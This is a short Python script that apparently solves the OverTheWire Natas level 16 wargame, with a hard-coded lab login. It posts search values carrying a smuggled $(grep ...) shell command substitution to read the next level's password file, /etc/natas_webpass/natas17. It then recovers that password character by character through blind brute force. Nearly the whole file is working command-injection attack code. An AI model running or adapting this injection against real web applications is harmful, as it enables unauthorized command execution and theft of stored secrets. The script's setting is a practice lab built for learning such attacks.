import requests
import string

user = 'natas16'
password = 'hPkjKYviLQctEW33QmuXL6eDVfMW4sGo'
url = 'http://natas16.natas.labs.overthewire.org'

valid_chars = ""
password_guess = ""
characters = string.ascii_letters + string.digits  # a-z, A-Z, 0-9

session = requests.Session()
session.auth = (user, password)

# Step 1: Identify valid characters in the password
for char in characters:
    if "kati" not in session.post(url, data={'needle': f'$(grep {char} /etc/natas_webpass/natas17)kati'}).text:
        valid_chars += char

# Step 2: Brute-force password one character at a time
for _ in range(32):  # Password length is 32
    for char in valid_chars:
        if "kati" not in session.post(url, data={'needle': f'$(grep ^{password_guess + char} /etc/natas_webpass/natas17)kati'}).text:
            password_guess += char
            break

print("Password:", password_guess)
